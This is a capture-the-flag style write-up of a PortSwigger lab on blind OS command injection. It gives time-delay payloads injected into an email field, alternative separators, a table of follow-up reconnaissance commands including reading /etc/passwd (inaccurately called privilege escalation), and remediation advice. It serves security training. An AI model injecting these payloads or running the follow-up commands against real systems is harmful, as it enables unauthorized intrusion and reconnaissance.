# Lab: Blind OS Command Injection with Time Delays

- **Platform:** PortSwigger Web Security Academy
- **Category:** OS Command Injection
- **Difficulty:** Practitioner
- **Status:** Solved

## Objective

Exploit a blind OS command injection vulnerability to cause a 10-second delay without receiving command output in the HTTP response.

## Exploitation

1. Intercept the feedback submission request using Burp Suite.
2. Modify the `email` parameter with this payload:

```text
email=x||ping+-c+10+127.0.0.1||
```

3. Forward the modified request.
4. Observe that the server response is delayed by approximately 10 seconds.

## Alternative Payloads

Depending on shell syntax and command context, other command separators may work:

```bash
x; ping -c 10 127.0.0.1
x| ping -c 10 127.0.0.1
x&& ping -c 10 127.0.0.1
```

These are context-dependent alternatives; the documented `||` payload is the confirmed solution.

## Once attacker confirms this vulnerability He can use the following commands for priviledge escalation

| Command | Purpose |
|---|---|
| `whoami` | Identify the current user |
| `cat /etc/passwd` | Read Linux user account information |
| `find /var/www -type f` | Locate website files |
| `uname -a` | Identify OS and kernel information |
| `sleep 30` | Create a 30-second delay |
| `ip addr` | View network interface information |

## Result

The injected command caused the expected 10-second delay, confirming blind OS command injection. The lab was successfully solved.

## Key Finding

Blind OS command injection can be detected through time-based behavior even when command output is not reflected in the HTTP response.

## Important Technical Explanation

- `||` is the shell OR operator. The second command executes if the preceding command fails.
- `ping -c 10 127.0.0.1` sends 10 ICMP echo requests to the loopback address.
- The response delay provides a time-based side channel indicating command execution.

## Remediation

- Avoid passing user-controlled input directly to shell commands.
- Use safe APIs instead of shell execution.
- Validate input using strict allowlists.
- Run application processes with least privilege.

## Reference

[PortSwigger – Blind OS Command Injection with Time Delays](https://portswigger.net/web-security/os-command-injection/lab-blind-time-delays)
